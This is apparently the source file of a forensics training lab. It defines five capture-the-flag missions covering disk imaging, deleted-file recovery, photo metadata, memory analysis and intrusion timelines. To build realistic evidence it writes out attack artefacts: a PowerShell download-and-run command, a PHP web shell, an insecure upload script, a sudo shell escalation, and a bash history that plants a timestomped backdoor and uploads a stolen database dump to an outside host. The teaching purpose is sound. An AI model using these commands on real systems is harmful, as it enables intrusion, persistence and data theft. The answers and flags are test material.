import { bench } from '../../engine/kit.js';
import { buildDisk, jpeg, pdf, zip, noise, buildMemory, openFs, START as SECTOR } from '../../engine/disk.js';
import { isoTime } from '../../engine/forensics.js';
import { sha256, pick, rand, syslogDate, clfDate } from '../../engine/util.js';
import { flagFor, submitStep } from '../helpers.js';

const BENCH = { entry: { host: 'bench', user: 'analyst' } },
  HOME = '/home/analyst';
/* a moment some days ago, on the learner's own clock */
const day = (ago, h, m = 0, s = 0) => {
  const d = new Date();
  d.setDate(d.getDate() - ago);
  d.setHours(h, m, s, 0);
  return d.getTime();
};
const clock = (t) => isoTime(t / 1000).slice(11),
  date = (t) => isoTime(t / 1000).slice(0, 10);
const names = (h, re) => h.fs.walk(HOME).filter((p) => h.fs.get(p).type === 'f' && re(h.fs.read(p)));
const ip = () => `203.0.113.${rand(20, 230)}`;

export const FORENSICS = [
  {
    id: 'for-image',
    track: 'Forensics',
    level: 1,
    time: 12,
    title: 'Copy a USB stick without changing it',
    brief: `A USB stick was found in the desk of someone who left the company in a hurry. It may end up in court, so it has to stay **exactly** as it was found.\n\nThat is harder than it sounds. Opening a stick the normal way already writes to it, and one changed byte is enough to make people doubt everything on it. So you lock it, make a copy that is identical to the last byte, prove that it is identical, and then work only on the copy.\n\nThe stick is plugged in. The seizure label is in \`~/case/label.txt\`. If you change the stick by accident, restart the mission.`,
    build(w) {
      const flag = (this._flag = flagFor('untouched')),
        t = day(6, 17, 20),
        img = (this._img = buildDisk(
          [
            {
              path: '/handover.txt',
              c: `Handover, for whoever gets my desk\n\nThe server room code is on the back of the calendar.\nThe rest of my notes: ${flag}\n`,
              t: { m: t },
            },
            { path: '/photos/desk.jpg', c: jpeg({ Make: 'Kestrel', Model: 'K2' }), t: { m: t - 9e8 } },
            { path: '/photos/team.jpg', c: jpeg({ Make: 'Kestrel', Model: 'K2' }, 14000), t: { m: t - 8e8 } },
            { path: '/work/hours.csv', c: `week,hours\n48,41\n49,39\n50,${rand(20, 44)}\n`, t: { m: t - 3e8 } },
          ],
          { label: 'KESTREL', blocks: 1024, t },
        ));
      const hash = (this._hash = sha256(img));
      this._h = bench(w, {
        disks: {
          sda: {
            img: buildDisk([{ path: '/old-reports.txt', c: 'Reports of last year.\n', t: { m: day(200, 9) } }], {
              label: 'ARCHIVE',
              blocks: 3072,
              t: day(200, 9),
              serial: rand(1, 1e9),
            }),
            model: 'Archive disk',
          },
          sdb: { img, model: 'Kestrel 2MB' },
        },
        files: {
          '~/case/label.txt': `EVIDENCE LABEL\nitem      1 USB stick, Kestrel, 2 MB\nfound     desk 14, second drawer, ${date(t + 864e5)}\nsealed    yes\nsha256    ${hash}\n`,
        },
      });
      return BENCH;
    },
    audit(w) {
      const h = w.hosts.bench,
        m = [...(h.fs.mounts || new Map()).values()];
      return [
        [h.fs.read('/dev/sdb') === this._img, 'the stick is exactly as it was found'],
        [!!h.fs.get('/dev/sdb').wp, 'the stick is locked against writing'],
        [names(h, (c) => c === this._img).length > 0, 'an identical copy is in your home folder'],
        [m.length > 0 && m.every((q) => q.ro && !q.src.startsWith('/dev/')), 'only the copy is open, and read-only'],
      ];
    },
    steps: [
      {
        do: 'List the disks of this machine and compare them with the label. Under which **name** is the stick plugged in?',
        hint: 'cat case/label.txt   then   lsblk   Compare the size and the model.',
        ask: {
          accept: ['sdb', '/dev/sdb'],
          why: 'Always check this first. Mixing up two disks is how evidence gets overwritten.',
          nope: 'The label gives the maker and the size. Two disks are listed besides your own.',
        },
      },
      {
        do: 'Lock the stick, so that nothing on this machine can write to it.',
        hint: 'sudo blockdev --setro /dev/sdb   Check with lsblk: the RO column shows 1.',
        check: (p) => p.host('bench').fs.get('/dev/sdb').wp && p.host('bench').fs.read('/dev/sdb') === p._mission._img,
      },
      {
        do: 'Copy the whole stick, byte for byte, into a file called `stick.dd` in your home folder.',
        hint: 'sudo dd if=/dev/sdb of=stick.dd bs=1M   "if" is the input, "of" is the output. Never swap them.',
        check: (p) => names(p.host('bench'), (c) => c === p._mission._img).length > 0,
      },
      {
        do: 'Prove it. Work out the **SHA-256** of your copy and compare it with the one on the label.',
        hint: 'sha256sum stick.dd   then   cat case/label.txt',
        check: (p) =>
          p.cmds.some(
            (c) =>
              /sha256sum/.test(c.line) &&
              c.out.includes(p._mission._hash) &&
              !/^\s*(sudo\s+)?sha256sum\s+\/dev\/\S+\s*$/.test(c.line),
          ),
      },
      {
        do: 'A stick is a whole disk: first a small table, then the part with the files. Read the table of your copy. At which **sector** does the Linux partition start?',
        hint: 'mmls stick.dd   Read the Start column of the line that ends in Linux.',
        ask: {
          accept: ['2048', '0000002048'],
          why: 'A sector is 512 bytes, so the files begin at byte 2048 x 512 = 1048576.',
          nope: 'It is the number in the Start column of the Linux line.',
        },
      },
      {
        do: 'Open the **copy**, read-only, in the folder `/mnt`. Then look around.',
        hint: 'sudo mount -o ro,loop,offset=1048576 stick.dd /mnt   then   ls -R /mnt   then   cat /mnt/handover.txt',
        check: (p) =>
          [...(p.host('bench').fs.mounts || new Map()).values()].some((m) => m.ro && !m.src.startsWith('/dev/')),
      },
      submitStep(
        'Submit the flag from the handover note. `labcheck` tells you whether your work would hold up in court.',
        'cat /mnt/handover.txt   then   submit FLAG{...}',
      ),
    ],
  },
  {
    id: 'for-deleted',
    track: 'Forensics',
    level: 2,
    time: 15,
    title: 'Bring back deleted files',
    brief: `A price list has reached a competitor. The sales laptop it came from was cleaned up the evening before: several files are gone, and the bin is empty.\n\n**Deleting** a file does not remove it. The system crosses out its name and marks its space as free. Until something else is written there, the content stays. Every file also has a number, its **inode**, which remembers its times and where its data is.\n\nA checked copy of the laptop's data partition is in \`~/case/laptop.dd\`. The partition starts at sector 2048.`,
    build(w) {
      const flag = (this._flag = flagFor('not-gone')),
        t = day(3, 18, 5),
        gone = (this._gone = t + rand(20, 50) * 60000 + rand(1, 59) * 1000),
        buyer = (this._buyer =
          pick(['h.larsen', 'm.okafor', 'j.reyes']) + '@' + pick(['northpeak.example', 'ridgeline.example']));
      const list =
        (this._list = `item,buying price,lowest price\nrope 60m,41,${rand(70, 80)}\nstove,22,${rand(38, 45)}\ntent,96,${rand(150, 170)}\nlantern,9,${rand(16, 20)}\n`);
      const img = (this._img = buildDisk(
        [
          { path: '/documents/holiday.txt', c: 'Two weeks in March. Ask about the cabin.\n', t: { m: day(40, 12) } },
          {
            path: '/documents/call-list.csv',
            c: `name,phone\nAda,555-0${rand(100, 199)}\nBo,555-0${rand(100, 199)}\n`,
            t: { m: day(20, 10) },
          },
          {
            path: '/documents/shopping.txt',
            c: 'milk, bread, batteries\n',
            t: { m: day(12, 10) },
            del: day(9, 12, 31, 4),
          },
          { path: '/documents/prices-internal.csv', c: list, uid: 1000, t: { m: day(5, 9, 12) }, del: gone },
          { path: '/documents/todo.txt', c: 'call the dentist\n', t: { m: day(8, 9) }, del: gone + 4000 },
          { path: '/outbox', dir: true, t: { m: t } },
          {
            path: '/outbox/offer.pdf',
            c: pdf(
              `To: ${buyer}\nSubject: as agreed\nAttached is the internal price list.\nPayment to the account you have.\nReference ${flag}\n`,
              { Author: 'sales03', Creator: 'Tayri Writer' },
            ),
            t: { m: gone - 600000 },
            del: gone + 9000,
            lost: true,
          },
          { path: '/photos/hut.jpg', c: jpeg({ Make: 'Fenn', Model: 'P4' }), t: { m: day(60, 14) } },
        ],
        { label: 'SALES03', t },
      ));
      const v = openFs(img, SECTOR);
      this._ino = v.walk().find((e) => e.name === 'prices-internal.csv').ino;
      this._count = v.walk().filter((e) => e.del).length;
      this._pdf = v.walk().find((e) => e.name === 'offer.pdf').ino;
      bench(w, {
        files: {
          '~/case/laptop.dd': img,
          '~/case/notes.txt':
            'laptop.dd    data partition of sales03, copied and checked\nOffset       2048\nQuestion     who got the internal price list?\n',
        },
      });
      return BENCH;
    },
    steps: [
      {
        do: 'List the deleted files in the image. They are marked with a star. **How many** are there?',
        hint: 'fls -r -d -o 2048 case/laptop.dd   -r looks into all folders, -d shows only deleted names. Count the lines.',
        ask: {
          accept() {
            return [String(this._count), ['zero', 'one', 'two', 'three', 'four', 'five'][this._count]];
          },
          why: 'The names survived, because deleting only crosses them out.',
          nope: 'Count the lines that contain a star.',
        },
      },
      {
        do: 'One of them is a price list. The number in front of the name is its inode. Read the content of that inode and save it as `prices.csv`.',
        hint: 'icat -o 2048 case/laptop.dd NUMBER > prices.csv   then   cat prices.csv',
        check: (p) => names(p.host('bench'), (c) => c === p._mission._list).length > 0,
      },
      {
        do: 'Now ask the inode itself. At what **time** was the price list deleted?',
        hint: 'istat -o 2048 case/laptop.dd NUMBER   Read the line "Deleted". Answer like 18:30:05.',
        ask: {
          accept() {
            const c = clock(this._gone);
            return [c, `${date(this._gone)} ${c}`, c.slice(0, 5)];
          },
          why: 'Working hours were over, and only one person was still in the building. A time like this is often worth more than the file.',
          nope: 'It is the time on the "Deleted" line, hours:minutes:seconds.',
        },
      },
      {
        do: 'Try the same with `offer.pdf`. This time you get nothing. **How many bytes** does its inode still know about?',
        hint: 'fls -r -d -o 2048 case/laptop.dd   gives you the number. Then   istat -o 2048 case/laptop.dd NUMBER   and read the size.',
        ask: {
          accept: ['0', '0 bytes', 'zero'],
          why: 'The inode has forgotten where the data was. The data does not know that, and is still lying there.',
          nope: 'Read the "size" line of that inode.',
        },
      },
      {
        do: 'Look for the file without the help of the file system. Files of a kind begin and end with the same bytes, so a **carver** can cut them out of the raw image. Carve all PDFs into a folder `found`.',
        hint: 'foremost -t pdf -i case/laptop.dd -o found   then   ls -R found',
        check: (p) =>
          p
            .host('bench')
            .fs.walk(HOME)
            .some((q) => /\.pdf$/.test(q) && p.host('bench').fs.read(q).includes(p._mission._flag)),
      },
      {
        do: 'Read the text in the recovered PDF. To which **e-mail address** did the price list go?',
        hint: 'strings found/pdf/*.pdf',
        ask: {
          accept() {
            return this._buyer;
          },
          why: 'Name, time and receiver, all from files that were "gone".',
          nope: 'It is in the line that starts with "To:".',
        },
      },
      submitStep('Submit the flag from the same letter.', 'It is in the line "Reference". submit FLAG{...}'),
    ],
  },
  {
    id: 'for-photo',
    track: 'Forensics',
    level: 2,
    time: 14,
    title: 'Find out who took a photo',
    brief: `Photos from inside the warehouse have appeared where they should not. Security copied a folder from a shared drive and wants to know who took them.\n\nA file is more than its name. The first bytes say what it **really** is, whatever the ending claims. And cameras write **metadata** into every photo: the time, the model, often the place, and the camera's serial number.\n\nThe folder is \`~/case/shared\`. In \`~/case/staff\` is one ordinary photo from each of four colleagues, taken with their own cameras.`,
    build(w) {
      const flag = (this._flag = flagFor('metadata')),
        P = ['ines', 'marek', 'tove', 'yusuf'],
        S = P.map(() => String(rand(10000000, 99999999))),
        i = rand(0, 3),
        who = (this._who = P[i]),
        models = [
          ['Fenn', 'P4'],
          ['Kestrel', 'K2'],
          ['Fenn', 'P4'],
          ['Kestrel', 'K2'],
        ],
        t = day(11, 22, 41),
        stamp = (q) => isoTime(q / 1000).replaceAll('-', ':');
      this._serial = S[i];
      const cam = (k, q, more = {}) => ({
          Make: models[k][0],
          Model: models[k][1],
          'Serial Number': S[k],
          'Date/Time Original': stamp(q),
          ...more,
        }),
        anon = (q, title) => ({ Make: 'Fenn', Model: 'P4', 'Date/Time Original': stamp(q), Title: title });
      const F = {};
      P.forEach((n, k) => (F[`~/case/staff/${n}.jpg`] = jpeg(cam(k, day(30 + k * 9, 13, 5 + k)), 5000 + k * 900)));
      ['harbour', 'meadow', 'lighthouse', 'station', 'bridge'].forEach(
        (n, k) => (F[`~/case/shared/${n}.jpg`] = jpeg(anon(day(50 + k * 3, 11, 10 * k), n), 7000 + k * 400)),
      );
      const real = pick(['meadow', 'station', 'bridge']);
      this._odd = real;
      F[`~/case/shared/${real}.jpg`] = zip({
        'warehouse/gate.jpg': jpeg(
          cam(i, t, {
            'GPS Position': `${rand(58, 60)} deg ${rand(10, 50)}' 12.4" N, 10 deg ${rand(10, 50)}' 3.1" E`,
            'User Comment': 'back gate, no camera here',
          }),
          8000,
        ),
        'warehouse/read-me.txt':
          'The plan is not in here. It is where it is always lit at night.\nLook behind the picture.\n',
      });
      F['~/case/shared/lighthouse.jpg'] += zip({
        'plan.txt': `Thursday, after the second round.\nBack gate. Bring the van.\n${flag}\n`,
      });
      bench(w, { files: F });
      return BENCH;
    },
    steps: [
      {
        do: 'Every file in the folder ends in `.jpg`. Check what they really are. **Which one** is not a photo?',
        hint: 'file case/shared/*   It reads the first bytes and ignores the name.',
        ask: {
          accept() {
            return [`${this._odd}.jpg`, this._odd, `case/shared/${this._odd}.jpg`];
          },
          why: 'It begins with PK, the mark of a zip archive.',
          nope: 'One line does not say JPEG.',
        },
      },
      {
        do: 'Unpack that file in your home folder.',
        hint: 'unzip case/shared/NAME.jpg   Put in the name you found.',
        check: (p) =>
          names(p.host('bench'), (c) => c.startsWith('\xff\xd8') && c.includes('no camera here')).length > 0,
      },
      {
        do: 'Read the metadata of the photo that was inside. What is the **serial number** of the camera?',
        hint: 'exiftool warehouse/gate.jpg',
        ask: {
          accept() {
            return this._serial;
          },
          why: 'The model fits many cameras. The serial number fits one.',
          nope: 'It is on the line "Serial Number".',
        },
      },
      {
        do: 'Compare it with the photos of the four colleagues. **Whose** camera was it?',
        hint: 'exiftool -SerialNumber case/staff/*.jpg',
        ask: {
          accept() {
            return [this._who, `${this._who}.jpg`, `case/staff/${this._who}.jpg`];
          },
          why: 'It proves which camera was used. Who held it is the next question, and a careful report says so.',
          nope: 'Look for the same number in the list. The file name above it is the answer.',
        },
      },
      {
        do: 'Read the note that was next to the photo. It points to a picture in the shared folder that carries something behind its last byte. **Which file** is it?',
        hint: 'cat warehouse/read-me.txt   What is always lit at night? Check your guess with   unzip -l case/shared/NAME.jpg',
        ask: {
          accept: ['lighthouse.jpg', 'lighthouse', 'case/shared/lighthouse.jpg'],
          why: 'A photo ends with a fixed mark, and viewers ignore what comes after it. That makes it a hiding place.',
          nope: 'Think of a building by the sea.',
        },
      },
      submitStep(
        'Take out what is hidden behind that picture, and submit the flag.',
        'unzip case/shared/lighthouse.jpg   then   cat plan.txt',
      ),
    ],
  },
  {
    id: 'for-memory',
    track: 'Forensics',
    level: 3,
    time: 18,
    title: 'Read the memory of a running computer',
    brief: `The computer at the reception, **ws12**, talks to a stranger on the internet. The virus scanner finds nothing, because the malware removed its own files as soon as it ran. Now it lives only in **memory**, and a restart would wipe the last traces.\n\nSomebody did the right thing. They left the computer on and saved its memory into a file, \`~/case/ws12.mem\`. In it is everything that was running at that moment: programs, connections, and text that was never saved.\n\nThe tool for this is **Volatility**, \`vol\`. Each of its plugins answers one question.`,
    build(w) {
      const flag = (this._flag = flagFor('in-memory')),
        host = (this._host = ip()),
        c2 = (this._c2 = `198.51.100.${rand(20, 230)}`),
        port = (this._port = pick([443, 8443, 4444])),
        t0 = day(1, 8, 2) / 1000,
        N = (() => {
          const used = new Set();
          return () => {
            let n;
            do n = rand(180, 2100) * 4;
            while (used.has(n));
            used.add(n);
            return n;
          };
        })(),
        inner = `IEX (New-Object Net.WebClient).DownloadString('http://${host}/invoice.ps1')`,
        enc = btoa([...inner].map((ch) => ch + '\0').join(''));
      const S = 'C:\\Windows\\System32\\',
        id = {
          wininit: N(),
          services: N(),
          lsass: N(),
          winlogon: N(),
          explorer: N(),
          s1: N(),
          s2: N(),
          s3: N(),
          spool: N(),
          outlook: N(),
          word: N(),
          ps: N(),
          con: N(),
          bad: N(),
          chrome: N(),
        };
      this._pid = id.bad;
      const procs = [
        ['System', 4, 0, ''],
        ['smss.exe', 364, 4, S + 'smss.exe'],
        ['wininit.exe', id.wininit, 364, 'wininit.exe'],
        ['services.exe', id.services, id.wininit, S + 'services.exe'],
        ['lsass.exe', id.lsass, id.wininit, S + 'lsass.exe'],
        ['svchost.exe', id.s1, id.services, S + 'svchost.exe -k DcomLaunch -p'],
        ['svchost.exe', id.s2, id.services, S + 'svchost.exe -k NetworkService -p'],
        ['svchost.exe', id.s3, id.services, S + 'svchost.exe -k LocalService -p'],
        ['spoolsv.exe', id.spool, id.services, S + 'spoolsv.exe'],
        ['winlogon.exe', id.winlogon, 364, 'winlogon.exe'],
        ['explorer.exe', id.explorer, id.winlogon, 'C:\\Windows\\explorer.exe'],
        ['chrome.exe', id.chrome, id.explorer, '"C:\\Program Files\\Chrome\\chrome.exe"'],
        ['OUTLOOK.EXE', id.outlook, id.explorer, '"C:\\Program Files\\Office\\OUTLOOK.EXE"'],
        [
          'WINWORD.EXE',
          id.word,
          id.outlook,
          '"C:\\Program Files\\Office\\WINWORD.EXE" /n "C:\\Users\\reception\\Downloads\\invoice-0817.docm"',
        ],
        ['powershell.exe', id.ps, id.word, `powershell.exe -nop -w hidden -enc ${enc}`],
        ['conhost.exe', id.con, id.ps, S + 'conhost.exe 0x4'],
        [
          'svchost.exe',
          id.bad,
          id.ps,
          'C:\\Users\\reception\\AppData\\Local\\Temp\\svchost.exe',
          `keylog buffer\0reception@tayri.lab\0Visitor list for Thursday\0exit code ${rand(1000, 9999)}\0sent to ${c2}:${port}\0key=${flag}\0`,
        ],
      ].map(([name, pid, ppid, cmd, mem], k) => ({
        name,
        pid,
        ppid,
        cmd,
        mem: mem || (name === 'chrome.exe' ? 'https://intranet.tayri.lab/visitors' : ''),
        t: Math.floor(t0 + (k < 13 ? k * 7 : 5300 + k * 11)),
      }));
      const net = [
        { pid: id.s1, local: '0.0.0.0:135', peer: '0.0.0.0:0', state: 'LISTENING' },
        { pid: 4, local: '0.0.0.0:445', peer: '0.0.0.0:0', state: 'LISTENING' },
        { pid: id.chrome, local: '10.10.20.112:50113', peer: '10.10.10.20:443', state: 'ESTABLISHED' },
        { pid: id.outlook, local: '10.10.20.112:50090', peer: '10.10.10.25:993', state: 'ESTABLISHED' },
        { pid: id.ps, local: '10.10.20.112:50141', peer: `${host}:80`, state: 'CLOSED' },
        { pid: id.bad, local: '10.10.20.112:50144', peer: `${c2}:${port}`, state: 'ESTABLISHED' },
      ];
      bench(w, {
        files: {
          '~/case/ws12.mem': buildMemory({
            procs,
            net,
            os: {
              'Kernel Base': '0xf80514000000',
              Is64Bit: 'True',
              NtMajorVersion: '10',
              SystemTime: isoTime(t0 + 7200),
            },
          }),
        },
      });
      return BENCH;
    },
    steps: [
      {
        do: 'Every program was started by another one. Print that family tree. Word opened a document and then started a program that no document needs. **Which one?**',
        hint: 'vol -f case/ws12.mem windows.pstree   The stars show the depth. Look at the line below WINWORD.EXE.',
        ask: {
          accept: ['powershell.exe', 'powershell'],
          why: 'An office program that starts a command shell is one of the clearest signs of a malicious document.',
          nope: 'Look for the program whose PPID is the PID of WINWORD.EXE.',
        },
      },
      {
        do: 'Look at the full command it was started with. The long text after `-enc` is Base64. Decode it. From which **IP address** did it download something?',
        hint: 'vol -f case/ws12.mem windows.cmdline   Copy the text after -enc. Then   echo "TEXT" | base64 -d | iconv -f utf-16le',
        ask: {
          accept() {
            return [this._host, `http://${this._host}/invoice.ps1`, `http://${this._host}`];
          },
          why: 'It fetched a script and ran it straight from memory. The script itself was never saved to the disk.',
          nope: 'Decode the text. The address stands behind http://.',
        },
      },
      {
        do: 'Windows runs many programs called `svchost.exe`, all started by `services.exe`, from System32. One of them is a fake. What is its **PID**?',
        hint: 'vol -f case/ws12.mem windows.cmdline | grep svchost   One of them runs from a different folder.',
        ask: {
          accept() {
            return String(this._pid);
          },
          why: 'A familiar name is the cheapest disguise. The folder and the parent give it away.',
          nope: 'Compare the folders. The number is in the first column.',
        },
      },
      {
        do: 'To which **address and port** is the fake one connected?',
        hint: 'vol -f case/ws12.mem windows.netscan   Find the PID and read ForeignAddr. Answer like 192.0.2.1:80.',
        ask: {
          accept() {
            return [`${this._c2}:${this._port}`, this._c2];
          },
          why: 'Block this address on the firewall, then search the logs for other computers that talk to it.',
          nope: 'It is in the ForeignAddr column, on the line with that PID.',
        },
      },
      {
        do: 'Save the memory of this one program into a file.',
        hint: 'vol -f case/ws12.mem windows.memmap --pid NUMBER --dump   creates pid.NUMBER.dmp',
        check: (p) =>
          p
            .host('bench')
            .fs.walk('/')
            .some((q) => /pid\.\d+\.dmp$/.test(q) && p.host('bench').fs.read(q).includes(p._mission._flag)),
      },
      submitStep(
        'Read the text in it. The program was collecting something. Submit the flag you find.',
        'strings pid.NUMBER.dmp   The flag stands behind "key=".',
      ),
    ],
  },
  {
    id: 'for-timeline',
    track: 'Forensics',
    level: 5,
    time: 25,
    title: 'Piece together what an intruder did',
    brief: `Someone was inside **web01** at night. The server was switched off in the morning, and you have a checked copy of its disk: \`~/case/web01.dd\`, partition at sector 2048.\n\nThe intruder cleaned up. They deleted files and gave a new program an old date. But every file carries **four** times, and tools that fake one usually forget the others. Put all of them in one list, sorted, and the night tells its own story.\n\nYour report is \`~/case/report.txt\`. It has four blanks. Fill them in, and \`labcheck\` compares them with the evidence.`,
    build(w) {
      const flag = (this._flag = flagFor('timeline')),
        from = (this._ip = ip()),
        other = pick(['198.51.100.27', '198.51.100.63']),
        page = (this._page = pick(['thumb.php', 'resize.php', 'avatar.php'])),
        prog = (this._prog = pick(['healthd', 'diskstatd', 'clockd'])),
        dump = (this._dump = pick(['customers', 'orders', 'members']) + '.sql'),
        drop = `files-${rand(100, 999)}.example`;
      const T = (h, m, s) => day(1, h, m, s),
        m0 = rand(8, 20),
        old = day(700, 10, 12, 33),
        oldies = [day(720, 9, 3, 12), day(690, 15, 44, 2), day(655, 11, 27, 51)];
      const web = [],
        hit = (t, a, r, code, ua = 'Mozilla/5.0 (Windows NT 10.0) Firefox/140.0') =>
          web.push([t, `${a} - - [${clfDate(t)}] "${r} HTTP/1.1" ${code} ${rand(300, 9000)} "-" "${ua}"`]);
      for (let i = 0; i < 26; i++)
        hit(
          T(rand(0, 6), rand(0, 59), rand(0, 59)),
          pick(['198.51.100.14', '198.51.100.27', '198.51.100.63', '198.51.100.88']),
          `GET ${pick(['/', '/products?category=bags', '/reviews', '/uploads/hut.jpg', '/contact'])}`,
          200,
        );
      hit(T(1, 40, 3), other, 'POST /upload.php', 200);
      hit(T(2, m0, 11), from, 'GET /upload.php', 200, 'curl/8.4.0');
      hit(T(2, m0, 40), from, 'POST /upload.php', 200, 'curl/8.4.0');
      [48, 55].forEach((s) => hit(T(2, m0, s), from, `GET /uploads/${page}?c=id`, 200, 'curl/8.4.0'));
      hit(T(2, m0 + 2, 9), from, `GET /uploads/${page}?c=ls+-la`, 200, 'curl/8.4.0');
      web.sort((a, b) => a[0] - b[0]);
      const auth = [
        [T(1, 12, 5), 'sshd[2114]: Accepted publickey for ops from 10.10.20.5 port 50112 ssh2'],
        [
          T(2, m0 + 6, 2),
          'sudo: www-data : TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ;',
        ],
        [T(4, 30, 1), 'CRON[3301]: pam_unix(cron:session): session opened for user root'],
      ];
      const F = [
        { path: '/bin/ls', c: '\x7fELF ls' + noise(1500), mode: 0o755, t: { m: oldies[0] } },
        {
          path: '/etc/passwd',
          c: 'root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nops:x:1000:1000::/home/ops:/bin/bash\n',
          t: { m: day(300, 9) },
        },
        { path: '/etc/cron.d/backup', c: '15 1 * * * root /usr/local/bin/backup.sh\n', t: { m: day(400, 9) } },
        { path: `/etc/cron.d/${prog}`, c: `*/10 * * * * root /usr/local/bin/${prog}\n`, t: { m: T(2, m0 + 9, 4) } },
        {
          path: '/usr/local/bin/backup.sh',
          c: '#!/bin/bash\ncp /var/lib/shop/*.sql /var/backups/\n',
          mode: 0o755,
          t: { m: oldies[1] },
        },
        {
          path: '/usr/local/bin/rotate.sh',
          c: '#!/bin/bash\nmv /var/log/shop.log /var/log/shop.log.1\n',
          mode: 0o755,
          t: { m: oldies[2] },
        },
        {
          path: `/usr/local/bin/${prog}`,
          c: `\x7fELF ${noise(2100)}\0/bin/sh\0connect ${from}:443\0`,
          mode: 0o755,
          t: { m: old, a: T(2, m0 + 8, 31), c: T(2, m0 + 8, 31), b: T(2, m0 + 8, 20) },
        },
        { path: '/var/www/html/index.php', c: '<?php include "shop.php"; ?>\n', uid: 33, t: { m: day(120, 11) } },
        {
          path: '/var/www/html/upload.php',
          c: '<?php move_uploaded_file($_FILES["f"]["tmp_name"], "uploads/" . $_FILES["f"]["name"]); ?>\n',
          uid: 33,
          t: { m: day(120, 11, 2) },
        },
        {
          path: '/var/www/html/uploads/hut.jpg',
          c: jpeg({ Make: 'Fenn', Model: 'P4' }, 4000),
          uid: 33,
          t: { m: T(1, 40, 3) },
        },
        {
          path: `/var/www/html/uploads/${page}`,
          c: '<?php system($_GET["c"]); ?>\n',
          uid: 33,
          t: { m: T(2, m0, 40), a: T(2, m0 + 2, 9) },
        },
        {
          path: `/var/backups/${dump}`,
          c: `-- nightly dump\nINSERT INTO t VALUES (1,'${noise(40)}');\n`.repeat(20),
          t: { m: T(1, 15, 2), a: T(2, m0 + 12, 44) },
        },
        {
          path: '/var/backups/settings.sql',
          c: '-- settings\nINSERT INTO settings VALUES (1);\n',
          t: { m: T(1, 15, 1) },
        },
        { path: '/tmp/.x', dir: true, t: { m: T(2, m0 + 13, 5) } },
        { path: '/tmp/.x/a.tgz', c: noise(5000), t: { m: T(2, m0 + 13, 5) }, del: T(2, m0 + 17, 20), lost: true },
        {
          path: '/root/.bash_history',
          c: `cd /usr/local/bin\ncurl -s http://${from}/s -o ${prog}\nchmod 755 ${prog}\ntouch -r rotate.sh ${prog}\necho "*/10 * * * * root /usr/local/bin/${prog}" > /etc/cron.d/${prog}\nmkdir /tmp/.x\ntar czf /tmp/.x/a.tgz /var/backups/${dump}\ncurl -T /tmp/.x/a.tgz http://${drop}/in/\nrm /tmp/.x/a.tgz\nrm /root/.bash_history\nexit\n`,
          mode: 0o600,
          t: { m: T(2, m0 + 18, 2) },
          del: T(2, m0 + 18, 9),
        },
        {
          path: '/var/log/auth.log',
          c: auth.map(([t, l]) => `${syslogDate(t)} web01 ${l}\n`).join(''),
          t: { m: T(4, 30, 1), b: day(6, 0, 0, 2) },
        },
        {
          path: '/var/log/nginx/access.log',
          c: web.map((r) => r[1] + '\n').join(''),
          t: { m: web.at(-1)[0], b: day(6, 0, 0, 2) },
        },
      ];
      bench(w, {
        files: {
          '~/case/web01.dd': buildDisk(F, { label: 'web01-root', t: day(720, 8) }),
          '~/case/report.txt': `INCIDENT REPORT web01, night of ${date(T(2, 0, 0))}\n\nweb page they came in through:\ntheir IP address:\nprogram they left behind:\nfile they stole:\n`,
        },
      });
      this._night = date(T(2, 0, 0));
      return BENCH;
    },
    audit(w) {
      const r = (w.hosts.bench.fs.read(HOME + '/case/report.txt') || '').toLowerCase(),
        v = (re) => (r.match(re)?.[1] || '').trim(),
        is = (a, b) => a.split(/[\s/,]+/).includes(b.toLowerCase());
      return [
        [is(v(/came in through:(.*)/), this._page), 'the web page they came in through'],
        [is(v(/ip address:(.*)/), this._ip), 'their IP address'],
        [is(v(/left behind:(.*)/), this._prog), 'the program they left behind'],
        [is(v(/stole:(.*)/), this._dump), 'the file they stole'],
      ];
    },
    steps: [
      {
        do: 'Collect the times of all files into one list, sort it, and save it as `timeline.txt`.',
        hint: 'fls -r -m / -o 2048 case/web01.dd > body.txt   then   mactime -b body.txt > timeline.txt',
        check: (p) =>
          names(
            p.host('bench'),
            (c) =>
              /^\w{3} \w{3} \d\d \d{4} [\d:]+ +\d+ [.m][.a][.c][.b] /m.test(c) &&
              c.includes('/usr/local/bin/' + p._mission._prog),
          ).length > 0,
      },
      {
        do: "Look at the night in your report, from two o'clock on. In the four letters, **m** is changed, **a** is read, **c** is a change to the inode and **b** is born. A web page was born in a folder that should hold only pictures. **Which one?**",
        hint: 'grep " 02:" timeline.txt   Look for a name that ends in .php in the uploads folder.',
        ask: {
          accept() {
            return [this._page, `/var/www/html/uploads/${this._page}`, `uploads/${this._page}`];
          },
          why: 'It runs whatever command is in its address. That is called a web shell.',
          nope: 'It ends in .php, and it lies in /var/www/html/uploads.',
        },
      },
      {
        do: 'The web server logged every visit to that page. Read the log out of the image. Which **IP address** used it?',
        hint: 'fls -r -p -o 2048 case/web01.dd | grep access.log   gives you the inode. Then   icat -o 2048 case/web01.dd NUMBER | grep uploads',
        ask: {
          accept() {
            return this._ip;
          },
          why: 'Somebody else uploaded a picture that night too. Only this address called the page.',
          nope: 'Look for the lines with the name of the page and ?c= behind it.',
        },
      },
      {
        do: 'A program in `/usr/local/bin` says it was last changed two years ago. Its other times disagree. **Which one** was born that night?',
        hint: 'grep /usr/local/bin timeline.txt   Look for the one with a "b" that night and an "m" long ago. istat shows all its times.',
        ask: {
          accept() {
            return [this._prog, `/usr/local/bin/${this._prog}`];
          },
          why: 'Faking a date like this is called timestomping. The birth time is much harder to fake.',
          nope: 'Its name is in that list both long ago and in that night.',
        },
      },
      {
        do: "Root's command history was deleted last. Bring it back and read it. Which **file** did they pack and send away?",
        hint: 'fls -r -d -p -o 2048 case/web01.dd   then   icat -o 2048 case/web01.dd NUMBER   Read the line with tar.',
        ask: {
          accept() {
            return [this._dump, `/var/backups/${this._dump}`];
          },
          why: 'Now you know whom to warn: everybody whose data was in it.',
          nope: 'It is the last word of the tar command.',
        },
      },
      {
        do: 'Write your findings into `~/case/report.txt`, one behind each colon, and have them checked.',
        hint: 'nano case/report.txt   Save it. Then   labcheck',
        check: (p) => p._mission.audit(p.w).every((r) => r[0]),
      },
      submitStep('Submit the flag that labcheck gives you.', 'labcheck   then   submit FLAG{...}'),
    ],
  },
];
